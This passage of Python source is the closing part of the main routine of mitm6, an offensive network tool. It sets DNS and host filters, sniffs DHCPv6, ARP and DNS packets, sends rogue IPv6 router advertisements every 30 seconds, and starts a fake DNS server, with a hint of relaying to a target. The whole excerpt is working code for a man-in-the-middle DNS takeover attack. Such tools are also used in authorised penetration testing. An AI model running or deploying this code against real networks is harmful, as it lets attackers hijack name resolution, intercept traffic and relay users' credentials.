    dns_allow_entries = format_filter_entries(config.dns_allowlist, config.dns_ipv4_allowlist, config.dns_ipv6_allowlist)
    dns_block_entries = format_filter_entries(config.dns_blocklist, config.dns_ipv4_blocklist, config.dns_ipv6_blocklist)
    host_allow_entries = format_filter_entries(config.host_allowlist, config.host_ipv4_allowlist, config.host_ipv6_allowlist)
    host_block_entries = format_filter_entries(config.host_blocklist, config.host_ipv4_blocklist, config.host_ipv6_blocklist)

    print('Starting mitm6 using the following configuration:')
    print('Primary adapter: %s [%s]' % (config.default_if, config.selfmac))
    print('IPv4 address: %s' % (config.selfipv4 if config.selfipv4 else 'none'))
    print('IPv6 address: %s' % config.selfaddr)
    if config.localdomain is not None:
        print('DNS local search domain: %s' % config.localdomain)
    if not dns_allow_entries and not dns_block_entries:
        print('Warning: Not filtering on any domain, mitm6 will reply to all DNS queries.\nUnless this is what you want, specify at least one domain with -d')
    else:
        if not dns_allow_entries:
            print('DNS allowlist: *')
        else:
            print('DNS allowlist: %s' % ', '.join(dns_allow_entries))
            if config.relay and config.dns_allowlist and not matches_list(config.relay, config.dns_allowlist):
                print('Warning: Relay target is specified but the DNS query allowlist does not contain the target name.')
        if dns_block_entries:
            print('DNS blocklist: %s' % ', '.join(dns_block_entries))
    if host_allow_entries:
        print('Hostname allowlist: %s' % ', '.join(host_allow_entries))
    if host_block_entries:
        print('Hostname blocklist: %s' % ', '.join(host_block_entries))

    # Main packet capture thread
    bpf_filter = 'ip6 proto \\udp or arp or udp port 53'
    sniffer = None
    if AsyncSniffer is not None:
        sniffer = AsyncSniffer(
            iface=config.default_if,
            filter=bpf_filter,
            prn=lambda x: reactor.callFromThread(parsepacket, x),
            store=False,
        )
        sniffer.start()
    else:
        d = threads.deferToThread(
            sniff,
            iface=config.default_if,
            filter=bpf_filter,
            prn=lambda x: reactor.callFromThread(parsepacket, x),
            stop_filter=should_stop,
            store=0,
        )
        d.addErrback(print_err)

    # RA loop
    if not args.no_ra:
        loop = task.LoopingCall(send_ra)
        d = loop.start(30.0)
        d.addErrback(print_err)

    # Set up DNS
    dnssock, dnssock2 = setupFakeDns()
    reactor.adoptDatagramPort(dnssock.detach(), socket.AF_INET6, DatagramProtocol())
    if dnssock2 is not None:
        reactor.adoptDatagramPort(dnssock2.detach(), socket.AF_INET, DatagramProtocol())

    reactor.addSystemEventTrigger('before', 'shutdown', shutdownnotice, sniffer, config.arp_cache)
    reactor.run()


if __name__ == '__main__':
    main()
